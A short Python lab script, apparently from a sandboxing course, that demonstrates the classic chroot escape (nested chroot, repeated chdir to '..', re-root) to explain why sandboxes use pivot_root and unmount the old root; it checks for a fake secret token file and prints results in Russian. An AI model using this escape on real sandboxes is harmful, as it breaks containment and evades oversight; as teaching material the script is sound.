#!/usr/bin/env python3
"""chroot-escape.py -- why a sandbox uses pivot_root (+ umount of the old root), not plain chroot.
Run in the guest as agent inside a user namespace ("root" there has CAP_SYS_CHROOT):
    unshare -r python3 ~/lab/2-2/chroot-escape.py
chroot() changes only the path-lookup root of THIS process; the old tree stays mounted and a cwd outside
the root is not clamped -> classic escape. After pivot_root + umount of the old root there is nothing
above "/" any more (the pivot_root step runs this same file inside the new root)."""
import os, tempfile

SECRET = "/home/agent/.lab-secrets/lab-api-token.txt"   # FAKE fixture
os.chroot(tempfile.mkdtemp())   # the "sandbox": chroot into an empty dir ...
os.chdir("/")                   # ... and move the cwd inside it
print("песочница: chroot(пустой каталог); chdir('/')   -> ls / =", sorted(os.listdir("/")))
os.mkdir("/x")
os.chroot("/x")                 # the "root" inside: the cwd is now ABOVE the new root
for _ in range(64):
    os.chdir("..")              # '..' is not clamped for a cwd outside the root
os.chroot(".")                  # re-root at the top of whatever is still reachable
print("побег: mkdir /x; chroot /x; chdir('..') x64; chroot . -> ls / =", sorted(os.listdir("/"))[:8])
print("фиктивный секрет", SECRET, "виден:", os.path.exists(SECRET))
